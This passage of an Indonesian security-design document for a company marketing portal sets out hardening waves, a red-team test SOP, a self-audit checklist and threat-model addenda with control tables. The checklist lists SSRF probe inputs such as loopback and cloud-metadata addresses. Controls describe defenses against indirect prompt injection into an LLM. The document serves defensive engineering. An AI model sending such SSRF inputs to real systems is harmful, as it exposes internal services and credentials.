4. **Lockdown Jaringan Outbound SMTP, HTTP Dual-Stack IPv6, & GAS (`SEC-03`, `SEC-05`, `SEC-09`):**
   - Validator IP biner `inet_pton` (IPv4 + IPv6 mapped/NAT64/ULA/loopback/CGNAT/metadata) + `CURL_IPRESOLVE_V4` + normalisasi trailing-dot.
   - Kunci SMTP kustom hanya ke IP publik port `465`/`587` wajib TLS (hapus `none`), wajibkan input ulang password saat host/user berubah, sanitasi karakter envelope RFC 5321, dan sembunyikan banner TCP mentah.
   - Ubah `gas/Code.gs` menjadi *fail-closed* + sanitasi formula Google Sheets di `Code.gs` & `tkt_mkt_push_gas_webhook()` + kunci prefix `gas_webhook_url` ke `https://script.google.com/macros/s/`.

### Gelombang P1 — Skor Scanner `A+`, Supply-Chain, Sandbox & Anti-Enumeration (~30 Menit)
5. **Self-Hosted Tailwind/Lucide & CSP/HSTS Ketat (`SEC-07`, `SEC-10`):**
   - Build `marketing/assets/tailwind.min.css` & simpan `marketing/assets/vendor/lucide.min.js` lokal (0 CDN `@latest` pihak ketiga!), pindahkan inline config JS ke file eksternal, dan aktifkan header `CSP` ketat, `HSTS`, `X-Frame-Options: DENY`, `Permissions-Policy`, `COOP`, & `CORP`.
   - Pasang `CSP: sandbox` pada `doc_view` dan atribut `sandbox` + allowlist HTTPS pada `<iframe>` preview.
6. **Enkripsi `integrations.json`, Rate-Limit Lengkap & Anti-Enumeration (`SEC-08`, `SEC-11`, `SEC-12`, `SEC-14`, `SEC-15`):**
   - Enkripsi 5 secret di `integrations.json` dengan `AES-256-GCM`.
   - Perbaiki counter login (hanya hitung kegagalan + dummy bcrypt constant-time), batasi body JSON `512 KB`, aktifkan kuota harian pada `lead_send_email`, pasang rate-limit di seluruh endpoint sensitif, bersihkan versi PHP dari `?action=health` publik, rapikan RBAC `supervisor` untuk setting global, serta tambahkan pembatas anti-prompt-injection & PII masking NIK/NPWP.

### Gelombang P2 — Hardening `.htaccess`, Forensik Log & Session GC (~15 Menit)
7. **Defense-in-Depth Server & Visibilitas Blue-Team (`SEC-16`, `SEC-18`, `SEC-19`, `SEC-20`):**
   - Perbarui `marketing/.htaccess` (HTTPS mandiri + blokir dotfiles/backup/lock/example), tambahkan field `ip` & event `SECURITY` di `system_logs.json`, aktifkan session GC, dan perketat `.htaccess` `uploads/`.
   - Jalankan suite verifikasi keamanan otomatis (*Red-Team Simulation Regression Suite* secara lokal) + uji E2E 5 viewport untuk memastikan **0 regresi fitur & UI**.

---

## 7. SOP Keamanan Operasional, Persiapan Tes Red Team & Tanggap Insiden

Dokumen standar ini juga menetapkan **Standard Operating Procedure (SOP)** wajib bagi pengelola teknis dan tim operasional PT Teknotama Prakarsa Mulia:

### 7.1 SOP Persiapan Wajib Sebelum Pengujian Red Team Dimulai (*Pre-Pentest Checklist*)
1. **Backup Penuh Data Live via FTPS (WAJIB!):**
   - Sebelum tim Red Team mulai memindai server, unduh salinan cadangan penuh folder `/public_html/marketing/data/` (`users.json`, `leads.json`, `research_accounts.json`, `outbound.json`, `pricing.json`, `integrations.json`, `uploads/`, dll.), `/public_html/testimonials_data.json`, dan `/public_html/teknotama_secrets.php` ke penyimpanan lokal aman di luar repo Git.
   - *Alasan:* Pemindai otomatis Red Team (`Burp`/`ZAP`/`Nuclei`) akan mengirimkan ribuan input uji (termasuk ke form publik `kontak.html`) yang dapat mengotori data prospek dengan payload uji coba.
2. **Verifikasi Kekuatan Kredensial Aktif:**
   - Pastikan seluruh akun di `/marketing/` (`@farrel`, `@pakbram`, dan akun staf/uji) memakai password unik minimal **12+ karakter** (kombinasi huruf besar, kecil, angka, simbol — disimpan di Password Manager) dan **memiliki email pemulihan pribadi yang valid**.
   - Nonaktifkan atau hapus akun dummy pengujian lama (mis. akun `@uji` bila tidak sedang dipakai khusus oleh penguji).
   - Pastikan `cms_admin_key` di `teknotama_secrets.php` adalah string acak ber-entropi tinggi (minimal 32 karakter acak), bukan kata kamus yang mudah ditebak.
3. **Konfirmasi Rules of Engagement (RoE) dengan Mentor / Penguji:**
   - Pastikan apakah pengujian berstatus *Black-Box* (tanpa akun), *Grey-Box* (diberi 1 akun level `Marketing` untuk menguji eskalasi hak akses), atau *White-Box*, serta pastikan penguji tidak melakukan serangan *Volumetric DDoS* terhadap infrastruktur bersama penyedia hosting (`idwebhost`) di luar aplikasi `teknotama.com`.

### 7.2 SOP Tata Kelola Rahasia & Deployment Harian (*Secret & Release Hygiene*)
1. **Larangan Rahasia di Git (`Zero Secrets in Repo`):** Tidak boleh ada API key, password SMTP, `cms_admin_key`, maupun data pelanggan `.json` yang masuk ke `git commit` (selalu verifikasi `git status` & `git diff --cached` sebelum `git push`).
2. **Rotasi Kredensial Berkala:** Rotasi API key pihak ketiga (Groq/Gemini/OpenRouter/Tavily/Serper/Telegram) dan `cms_admin_key` minimal setiap **90 hari**, saat pergantian personel/mahasiswa magang selesai, atau **segera setelah sesi pengujian Red Team berakhir** (jika pengujian bersifat *White-Box* atau kredensial uji dibagikan).
3. **Audit Pra-Deploy:** Setiap rilis wajib lulus `php -l`, pengecekan kompatibilitas PHP `8.3.37` (dan `7.2.34` untuk file PHP root), `node --check`, pemeriksaan header HTTP, serta verifikasi HTTP `403` pada direktori terproteksi (`includes/`, `data/`, `config/`, `gas/`) dan file `*.md`.

### 7.3 SOP Pemantauan & Pemulihan Pasca-Tes Red Team (*Incident Response & Post-Test Triage*)
1. **Selama Pengujian Berlangsung:** Pantau menu `Pengaturan → System Logs` (khusus `Admin IT`) untuk melihat jejak deteksi event `SECURITY` / `WARN` / `ERROR` (visibilitas deteksi ini menunjukkan kemampuan *Blue Team monitoring* kepada mentor/penguji).
2. **Segera Setelah Pengujian Selesai:**
   - Ekspor `System Logs` ke CSV sebagai bukti lampiran laporan audit magang.
   - Bersihkan entri lead/prospek uji coba yang disuntikkan scanner dari `Pipeline & Site` / `Kotak Sampah` (atau pulihkan dari backup pra-tes jika penguji melakukan uji beban masif).
   - Rotasi password akun uji yang dipinjamkan ke tim Red Team dan verifikasi integritas seluruh file produksi via pengecekan ukuran byte FTPS.

### 7.4 Checklist Verifikasi Mandiri (*Self-Audit Matrix* — Acuan Trello `BE-1` & `OWASP WSTG`)
- [ ] Akses `/marketing/index.php` di jendela Incognito → otomatis redirect `302` ke `/marketing/login.php` tanpa membocorkan konten dashboard.
- [ ] Akses langsung `/marketing/data/leads.json`, `/marketing/data/users.json`, `/marketing/includes/bootstrap.php`, `/marketing/config/portal_config.example.php`, `/marketing/gas/Code.gs`, dan `/marketing/SECURITY.md` → seluruhnya ditolak **HTTP `403 Forbidden`** (atau `404` bila file `.md` tidak diunggah ke server).
- [ ] Klik tombol `Keluar` di sidebar lalu tekan tombol **Back** browser → dashboard tidak muncul dari cache (`Cache-Control: no-store`) dan sesi di server benar-benar mati.
- [x] Ganti/reset password akun → sesi akun tersebut yang sedang terbuka di browser/perangkat lain otomatis gugur pada request berikutnya *(terverifikasi via `session_nonce` & `password_updated_at` pada `v8.1`, `test_v81_security.php` HTTP `401`)*.
- [x] Kirim request `POST` ke `/marketing/api.php` tanpa header `X-CSRF-Token` atau dengan token salah → ditolak **HTTP `403`** + tercatat ke log `SECURITY`.
- [x] Login dengan akun peran `Marketing` (`staff`) lalu panggil paksa endpoint `integrations_save`, `business_save`, `user_save`, `trash_purge`, `pricing_save`, `sync_gas`, `rss_feed_*`, `rss_load_presets`, `funnel_traffic_save`, atau `export_csv&module=logs` → seluruhnya ditolak **HTTP `403`** di sisi server *(terverifikasi `v8.1`)*.
- [x] Masukkan URL internal (`http://127.0.0.1`, `http://169.254.169.254`, `http://[::1]`, `http://[::ffff:7f00:1]`, `http://[64:ff9b::a9fe:a9fe]`, IP desimal/oktal/hex) pada Riset Website, RSS Feed, maupun Host SMTP → seluruhnya ditolak proteksi SSRF *(terverifikasi `v8.1` IPv4/IPv6/NAT64 + `CURL_IPRESOLVE_V4` + TLS-only SMTP port `465`/`587`)*.
- [x] Pemindaian header HTTP di `/marketing/login.php` dan `/marketing/index.php` memiliki `Content-Security-Policy` ketat (tanpa `'unsafe-inline'`/`'unsafe-eval'` di `script-src`), `Strict-Transport-Security`, `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy`, dan `Permissions-Policy` dengan Tailwind lokal (`tailwind.min.css`) & `vendor/lucide.min.js` v0.468.0 lokal tanpa CDN `@latest` *(terverifikasi `test_v81_security_e2e.mjs` `0` CSP violation)*.

---

## 8. Addendum `v9.0` — Pemodelan Ancaman Multi-Tenant Label, Gudang SQLite & SEO CMS (`STATUS: IMPLEMENTED & TERVERIFIKASI — 25 Des 2026`)

Menindaklanjuti rencana ekspansi pada **[SEO_CMS_ANALYTICS_RFC.md](./SEO_CMS_ANALYTICS_RFC.md)** (25 Desember 2026), terdapat **3 batas kepercayaan baru (*Trust Boundaries* `TB-7` s.d. `TB-9`)** dan **7 persyaratan keamanan wajib (`SEC-V9-01` s.d. `SEC-V9-07`)** yang harus dipenuhi sejak baris kode pertama agar postur keamanan `OWASP ASVS v5.0 Level 2` (`v8.1`) tidak mengalami regresi:

### 8.1 Tambahan Batas Kepercayaan Baru (`TB-7` s.d. `TB-9`)
- **`TB-7` (Multi-Tenant Scope Boundary di Dalam `/marketing/`):** Ketika akun anggota non-sales (mis. berlabel `scopes: ["teknogame"]`) masuk melalui pintu login yang sama (`/marketing/login.php`), batas otorisasi kini berada **antar-label di dalam sesi terautentikasi**, bukan lagi sekadar *"sudah login vs belum login"*.
- **`TB-8` (Relational Analytics Store & Google Cloud OAuth2 Boundary):** Koneksi server-side ke `data/analytics_hub.sqlite3` (atau MySQL) serta pertukaran JWT `RS256` Service Account ke API Google (`oauth2.googleapis.com`, `searchconsole.googleapis.com`, `analyticsdata.googleapis.com`).
- **`TB-9` (Public Web Metadata Write Boundary — Fase 9B/9C):** Aliran data dari input form SEO CMS di `/marketing/` menuju `<head>` halaman publik (`/`, `/games/`, `/teknotools/`, `/teknoresearch/`, `/teknotaxai/`) yang dirender untuk seluruh pengunjung internet dan Googlebot.

### 8.2 Daftar Kontrol Wajib Pra-Rilis `v9.x` (`SEC-V9-01` s.d. `SEC-V9-07`)
| Kode Kontrol | Ancaman yang Dicegah (*OWASP Top 10 / ASVS*) | Aturan Implementasi & Verifikasi Wajib |
| :--- | :--- | :--- |
| **`SEC-V9-01`** | *Broken Object/Function Level Authorization (BOLA / IDOR)* lintas divisi | Partisi penuh `GET ?action=bootstrap` (jangan kirim JSON `leads`/`pricing`/`outbound`/`research_accounts`/`trash` bila user tidak punya scope `b2b_crm`/`*`), kunci seluruh 30+ action CRM dengan `tkt_mkt_require_scope('b2b_crm')`, dan kunci seluruh endpoint `analytics_*` / `seo_*` dengan filter `WHERE property_id IN (allowed_scopes)` di PHP (`HTTP 403` + log `SECURITY`). |
| **`SEC-V9-02`** | *Stored XSS, Head/Meta Redirect Injection, & Canonical Hijacking* di web publik | Larang total input HTML/script mentah di SEO CMS; escape seluruh atribut teks (`ENT_QUOTES | ENT_SUBSTITUTE`); kunci host `canonical` & `og:image` hanya ke `https://teknotama.com/...`; encode JSON-LD dari array tervalidasi dengan `JSON_HEX_TAG`; kunci mati tag GTM, verifikasi GSC, AdSense, `hreflang`, & Scholar `citation_*`. |
| **`SEC-V9-03`** | *SQL Injection* & pengunduhan langsung file database SQLite | Wajib `PDO::ATTR_EMULATE_PREPARES => false` + whitelist ketat nama kolom `ORDER BY`/dimensi; blokir eksplisit `*.sqlite*`, `*.db`, `*-wal`, `*-shm`, `*-journal` dengan `HTTP 403` di `marketing/.htaccess`. |
| **`SEC-V9-04`** | Kebocoran kunci Google Cloud & *Authenticated SSRF* via konfigurasi API | Wajib gunakan Service Account khusus berizin **`Viewer` / `Restricted` (Read-Only)**; enkripsi private key JSON dengan `AES-256-GCM` (`v2:` `data/.app_key`) dan jangan pernah kirim balik ke browser; kunci *hardcoded* host tujuan hanya ke domain resmi `*.googleapis.com`. |
| **`SEC-V9-05`** | *Quota Exhaustion / Application DoS* pada Google API & lock file | Query UI hanya membaca rollup SQLite lokal; sinkronisasi manual dibatasi `manager`+ dengan cooldown & rate-limit `HTTP 429`; worker otomatis memakai lock non-blocking terpisah `data/analytics_sync.lock` agar tidak mengganggu `auto_cron.lock`. |
| **`SEC-V9-06`** | Sabotase SEO (`noindex` massal / salah edit) tanpa jejak pemulihan | Kunci `index, follow` pada *money pages* utama, buat backup otomatis sebelum tulis file statis, catat diff sebelum/sesudah + IP di `seo_revisions`, dan sediakan `1-Click Rollback`. |
| **`SEC-V9-07`** | Regresi *Content-Security-Policy* atau *Supply-Chain Risk* dari library grafik | Render seluruh chart analitik memakai SVG/Canvas JS lokal (`assets/analytics-hub.js`) tanpa CDN eksternal dan tanpa inline JS sehingga header `Content-Security-Policy` `v8.1` tetap bebas `'unsafe-inline'`/`'unsafe-eval'`. |

> **Hasil Verifikasi Keamanan `v9.0` & `v9.0.1` (`25 Des 2026`):** Seluruh kontrol `TB-7`–`TB-9` dan `SEC-V9-01`–`SEC-V9-07` telah diimplementasikan dan terverifikasi otomatis tanpa regresi pada `v8.1`: `test_v81_security.php` **`87/87 PASS`**, `test_v81_security_e2e.mjs` **`36/36 PASS`**, `test_v9_full.php` **`77/77 PASS`**, `test_v9_ui_e2e.mjs` **`41/41 PASS`** (`0` pelanggaran CSP / CDN eksternal), serta **`v9.0.1` OAuth2 Read-Only** (`test_v901_oauth.php` **`28/28 PASS`**: enkripsi `v2:` secret/refresh_token/code, redirect URI terkunci anti Host-header poisoning, two-hop `SameSite=Strict` tanpa inline `<script>`, `hash_equals` user-binding `403`, single-use anti-replay `422`, & fallback Service Account utuh).

---

## 9. Addendum Pra-Implementasi `v9.1` — Jembatan Baca-Saja Lintas-Database (`TB-10`) & Guardrail Anti-Data-Leakage (`SEC-V91-01` s.d. `SEC-V91-05`)

**Tanggal Penyusunan:** 27 Desember 2026  
**Status:** `IMPLEMENTED & TERVERIFIKASI LOKAL (27 Des 2026 — test_v91_decision_intelligence.php 35/35 PASS)`  
**Rujukan Arsitektur:** [SEO_CMS_ANALYTICS_RFC.md (Bagian 12)](./SEO_CMS_ANALYTICS_RFC.md)

Untuk menjawab kebutuhan fusi data bisnis lintas-produk pada `v9.1` (*Decision Intelligence Engine*) tanpa menimbulkan kebocoran data (*data leakage*) antar-divisi maupun risiko korupsi/penguncian database pada aplikasi publik yang sedang berjalan, ditetapkan batas kepercayaan baru **`TB-10`** beserta **5 kontrol wajib (`SEC-V91-01` s.d. `SEC-V91-05`)**:

### 9.1 Batas Kepercayaan Baru: `TB-10` (*Cross-Subfolder First-Party Database Read Boundary*)
- **Definisi:** Pembacaan metrik konversi bisnis internal oleh proses PHP `/marketing/` dari penyimpanan milik zona lain di `/public_html/`:
  1. `marketing/data/leads.json` (data sensitif CRM B2B),
  2. `teknotools/data/teknotools.sqlite3` & `teknotools/data/teknotools_auth.sqlite3` (akun user publik, dompet kredit, kuota tool, waitlist Pro),
  3. `teknotaxai/data/teknotaxai.sqlite3` (telemetri harian simulator & kuota AI pajak — wajib patuh UU PDP No. 27/2022),
  4. `teknoresearch/content/` & `teknoresearch/data/store/` (metadata publikasi riset).

### 9.2 Kontrol Keamanan Wajib `v9.1` (`SEC-V91-01` s.d. `SEC-V91-05`)

| Kode Kontrol | Risiko / Ancaman yang Dicegah | Aturan Implementasi & Kriteria Uji Wajib |
| :--- | :--- | :--- |
| **`SEC-V91-01`** | **Kebocoran PII & Data Rahasia Klien (*PII / Confidential Data Leakage*)** lewat payload analitik atau Meja Kerja Analis | **Aggregate-Only Projection:** Query SQL & pembaca JSON di `decision_intelligence.php` **DILARANG KERAS** membaca atau mengembalikan kolom `email`, `display_name`, `password_hash`, `avatar_url`, `ip_hash`, `note`, `company_name`, `pic_name`, `whatsapp`, `boq_summary`, maupun nilai Rupiah penawaran. Hanya boleh mengekstrak angka bulat agregat (`COUNT`/`SUM`/`AVG`) per `(property_id, metric_date, slug_or_event)`. |
| **`SEC-V91-02`** | **Penguncian File (*SQLite Lock Contention*), Pembuatan DB Kosong Tak Sengaja, atau Kerusakan Transaksi Portal Sibling** | **Strict Read-Only & Non-Intrusive Access:** Wajib cek `is_file($db) && is_readable($db)` sebelum membuka file; buka database sibling menggunakan mode **Read-Only ketat (`SQLITE3_OPEN_READONLY` / `mode=ro`)** + `busyTimeout(2000)`; **dilarang** mengeksekusi DDL, `INSERT/UPDATE/DELETE`, atau `PRAGMA journal_mode` pada DB sibling; bungkus dalam `try/catch` *fail-safe* sehingga hash `SHA-256` file DB sibling terbukti **tidak berubah 1 bit pun** setelah dashboard diakses. |
| **`SEC-V91-03`** | **Kebocoran Inferensi Lintas-Divisi (*Cross-Tenant Inference Leakage*)** pada kalimat Root-Cause / Kesehatan Ekosistem | **Pre-Compute Scope Filtering:** Seluruh 5 mesin statistik wajib menerima hanya irisan `$targetProps` hasil `tkt_mkt_require_property_scope($user, ...)`. Jembatan DB untuk suatu subfolder **tidak boleh dipanggil sama sekali** jika subfolder tersebut tidak ada di `$targetProps` user. Bahkan user dengan `scopes: ["company_profile"]` (tanpa `b2b_crm`) hanya boleh melihat agregat konversi anonim web (`boq_calculated`, `survey_booking`, jumlah lead web), bukan rincian pipeline sales. |
| **`SEC-V91-04`** | **Indirect Prompt Injection & Halusinasi Angka** dari query pencarian Google liar saat merangkum narasi AI opsional | **Numeric-Grounded Prompting:** Endpoint narasi AI opsional hanya mengirim struktur angka statistik yang sudah selesai dihitung PHP; string keyword dari luar dibatasi panjangnya, disanitasi karakter kontrolnya, dibungkus tag `<untrusted_data>`, dan dilarang mengubah angka deterministik di kartu bukti. |
| **`SEC-V91-05`** | **CSV / Spreadsheet Formula Injection** saat Data Analyst mengunduh `Ekspor Bukti Hitungan (CSV)` | Seluruh string dimensi (`query_text`, `page_path`, `source_medium`, catatan revisi SEO) pada ekspor CSV Meja Kerja Analis wajib melewati `tkt_mkt_csv_safe_cell()` dan dikirim dengan header `X-Content-Type-Options: nosniff` + `Content-Security-Policy: default-src 'none'`. |

---

## 10. Addendum Pra-Implementasi `v10.0` — `TeknoAnalyticSystem` (`TAS`) Public Telemetry Ingestion (`TB-11`) & Kontrol `SEC-V10-01` s.d. `SEC-V10-06`

**Tanggal Penyusunan & Verifikasi:** 2 Januari 2027  
**Status:** `IMPLEMENTED & TERVERIFIKASI LOKAL (test_v10_tas_engine.php 31/31 PASS + test_v10_tas_e2e.mjs 29/29 PASS + test_v81_security_e2e.mjs 36/36 PASS)`  
**Rujukan Arsitektur:** [SEO_CMS_ANALYTICS_RFC.md (Bagian 13)](./SEO_CMS_ANALYTICS_RFC.md)

Berbeda dengan `v9.0–v9.1` yang hanya menarik data dari API Google di sisi server, **`TeknoAnalyticSystem` (`TAS`)** membuka satu titik penerimaan telemetri publik tanpa login (`/assets/tas/pulse.php`) yang menerima sinyal `navigator.sendBeacon()` dari kelima zona publik `teknotama.com`. Dalam pemodelan ancaman *Red Team*, setiap endpoint publik tanpa autentikasi yang menulis ke disk adalah permukaan serangan kritis yang wajib dikunci dengan **batas kepercayaan `TB-11`** dan **6 kontrol wajib (`SEC-V10-01` s.d. `SEC-V10-06`)**:

### 10.1 Batas Kepercayaan Baru: `TB-11` (*Unauthenticated Public First-Party Telemetry Ingestion Boundary*)
- **Aliran Data:** Browser pengunjung publik (`/` Company Profile, `/teknotools/`, `/games/`, `/teknoresearch/`, `/teknotaxai/`) $\xrightarrow{\text{POST JSON} \le 4\text{ KB}}$ `/assets/tas/pulse.php` (`ea-php83`) $\xrightarrow{\text{Atomic Append}}$ `marketing/data/tas_buffer/*.jsonl` (diblokir `HTTP 403`) $\xrightarrow{\text{Batch Drain}}$ `marketing/includes/tas_engine.php` $\rightarrow$ `analytics_hub.sqlite3`.

### 10.2 Kontrol Keamanan Wajib `v10.0` (`SEC-V10-01` s.d. `SEC-V10-06`)

| Kode Kontrol | Ancaman Red Team / Privasi yang Dicegah | Aturan Implementasi & Kriteria Uji Wajib |
| :--- | :--- | :--- |
| **`SEC-V10-01`** | **Pelanggaran Privasi UU PDP No. 27/2022 & Kebocoran PII / Token Rahasia di URL** | **Zero-PII & Cookieless Daily Rotating Salt:** Sensor `tas-client.js` **dilarang keras** membaca `.value` dari `<input>`/`<textarea>`, localStorage aplikasi, cookie, atau teks bebas di halaman. Query string sensitif (token/email/NPWP/kode OTP) wajib dibuang — hanya menyimpan `page_path` bersih + parameter pemasaran ter-whitelist (`utm_source`, `utm_medium`, `utm_campaign`, `ref`). Di server, `REMOTE_ADDR` langsung dipotong (`/24` IPv4, `/48` IPv6) dan di-hash searah memakai `HMAC-SHA256` dengan salt harian berputar; **IP mentah tidak pernah disimpan ke `.jsonl` maupun SQLite**. |
| **`SEC-V10-02`** | **Disk Exhaustion DoS, Flood Spam, & Metric Poisoning** (*penyerang mengirim jutaan request atau `aat_sec: 99999999` untuk merusak rata-rata*) | **Multi-Layer Ingestion Shield:** (1) Tolak selain `POST` (`405`) dan tolak payload `> 4.096 B` (`413`); (2) Wajib validasi `Origin: https://teknotama.com` (atau `Sec-Fetch-Site: same-origin`, dengan allowlist `127.0.0.1`/`localhost` hanya saat uji lokal); (3) Rate-limit ringan per hash subnet (`maks 90 pulse / menit`, `HTTP 429`); (4) *Circuit-breaker* kuota disk folder `tas_buffer/` (`maks 25 MB` — tolak tulis baru dengan aman bila penuh); (5) **Clamping Numerik Ketat** pada seluruh angka masuk (`0 <= aat_delta <= 120` detik per pulse, `0 <= scroll_pct <= 100`, `0 <= rage_clicks <= 20`) sehingga mustahil meracuni rata-rata metrik! |
| **`SEC-V10-03`** | **Stored XSS, Log Injection, & CSV Formula Injection** lewat `page_path`, `referrer`, `User-Agent`, atau selector elemen *Dead-Click* | Seluruh string masuk disanitasi dari karakter kontrol (`\x00-\x1F`), tag `<`/`>`, dan dibatasi panjangnya (`page_path <= 180` diawali `/`, `referrer_host <= 120`, `friction_target <= 64` hanya `[a-zA-Z0-9_#.\-]`). Di frontend `analytics-hub.js` wajib di-escape HTML/`textContent`, dan pada ekspor CSV wajib melewati `tkt_mkt_csv_safe_cell()`. |
| **`SEC-V10-04`** | **Broken Object Level Authorization (BOLA / Cross-Scope Leakage)** pada angka Realtime `Live Pulse 5m` & `Matriks Sinergi Lintas-Subfolder` | Seluruh pembacaan `tas_daily_rollup`, `tas_page_daily`, `live_5m.json`, dan `tas_bot_crawlers_daily` wajib difilter `WHERE property_id IN ($allowedProps)` di PHP. Matriks `tas_cross_zone_flows` hanya mengembalikan baris di mana **`from_property` DAN `to_property` keduanya berada di dalam `user.scopes`**, sehingga user berlabel tunggal `["teknogame"]` tetap `0` byte kebocoran informasi zona lain. |
| **`SEC-V10-05`** | **SQLite Lock Contention DoS & Isolasi Privilege Kolektor Publik** | `/assets/tas/pulse.php` diisolasi total: **tidak boleh** me-load `teknotama_secrets.php`, `users.json`, `leads.json`, `auth.php`, maupun membuka koneksi SQLite3. Direktori `/assets/tas/` wajib memiliki `.htaccess` sendiri yang mengunci `AddHandler application/x-httpd-ea-php83 .php`, `Options -Indexes`, `X-Content-Type-Options: nosniff`, dan `X-Robots-Tag: noindex, nofollow, noarchive`. |
| **`SEC-V10-06`** | **Pelanggaran CSP, Kerusakan Hidrasi React 19 `/games/`, atau Gangguan pada Portal Sibling** | `/assets/tas/tas-client.js` dimuat `defer` dari origin `'self'`, dibungkus `try { ... } catch (e) {}` senyap total, **tidak pernah memodifikasi/menyisipkan elemen DOM** di halaman publik (`0` risiko *React 19 hydration mismatch* di `/games/`), otomatis *no-op* bila path berada di `/marketing/`, `/teknoresearch/admin/`, `/games/manage-games`, atau `admin-testimoni.html`, dan menjaga `0` console error di kelima zona. |

---

## 11. Addendum `v10.1` — `Product Trend & Catalog-Gap Roadmap Radar` (`SEC-V101-01` s.d. `SEC-V101-04`)

**Tanggal Penyusunan & Verifikasi:** 2 Januari 2027  
**Status:** `IMPLEMENTED & TERVERIFIKASI LOKAL`  
**Rujukan Arsitektur:** [SEO_CMS_ANALYTICS_RFC.md (Bagian 14)](./SEO_CMS_ANALYTICS_RFC.md)

Modul `marketing/includes/product_radar.php` menghubungkan pemindai tren eksternal, pembaca katalog lokal (`games/play/*.html` & `teknotools/config/tools.php`), jembatan `tool_requests` di `teknotools/data/teknotools.sqlite3`, dan generator spesifikasi `Mini-GDD / Mini-PRD`. Empat kontrol keamanan wajib diterapkan:

| Kode Kontrol | Ancaman / Risiko yang Dicegah | Aturan Implementasi & Kriteria Uji Wajib |
| :--- | :--- | :--- |
| **`SEC-V101-01`** | **Broken Object/Function Level Authorization (BOLA)** antar tim produk (`teknogame` vs `teknotools` vs `b2b_crm`) | Endpoint `product_radar_overview`, `product_radar_refresh`, dan `product_radar_spec` hanya menerima `property_id` $\in \{\text{'teknogame'}, \text{'teknotools'}\}$ dan wajib memanggil `tkt_mkt_require_property_scope($user, $pid, $config)` di sisi server (`HTTP 403` + log `SECURITY` jika akun `teknogame` meminta `teknotools`, atau akun sales `b2b_crm` meminta salah satunya). Aksi mutasi cache/AI (`product_radar_refresh` & `product_radar_spec`) menolak peran `viewer` (`HTTP 403`). |
| **`SEC-V101-02`** | **Server-Side Request Forgery (SSRF) & Outbound Flood** pada penarik sinyal tren eksternal | URL sumber eksternal **dikunci hardcoded** di server (`itch.io` RSS HTML5 & `suggestqueries.google.com` JSON), tidak menerima URL arbitrer dari input user, tetap melewati validator IP publik IPv4/IPv6 `tkt_mkt_fetch_public_http()` (`timeout <= 4s`, `maxBytes <= 196 KB`), di-cache `12 jam` di `data/product_radar_cache.json`, dan dibatasi rate-limit `8x/jam` pada `product_radar_refresh` (`HTTP 429`). |
| **`SEC-V101-03`** | **Kebocoran Hash Identitas Pengusul Tool & Lock Contention Database `TeknoTools`** | Pembacaan tabel `tool_requests` pada `teknotools/data/teknotools.sqlite3` wajib memakai `tkt_mkt_di_open_sqlite_readonly()` (`SQLITE3_OPEN_READONLY` / `PRAGMA query_only = ON`) dan hanya memproyeksikan kolom publik non-PII (`title, description, category, status, votes_count` dengan `WHERE status != 'hidden'`) — **kolom `author_hash`, `voter_hash`, maupun tabel `tool_votes` tidak pernah disentuh**, serta hash `SHA-256` file `teknotools.sqlite3` wajib tetap identik `100%`. |
| **`SEC-V101-04`** | **Indirect Prompt Injection & Stored/DOM XSS** dari judul game eksternal, query autocomplete, atau teks usulan user publik | Seluruh string dari RSS itch.io, Google Autocomplete, dan `tool_requests` dibersihkan dari karakter kontrol & markup HTML (`<`/`>`), dibatasi panjangnya, dibungkus tag `<untrusted_data>` sebelum dikirim ke LLM untuk pembuatan `Mini-GDD / Mini-PRD`, dan dirender di `assets/analytics-hub.js` memakai `escapeHtml()` / `renderSafeMarkdown()` tanpa inline script (patuh Strict CSP `v8.1`). |
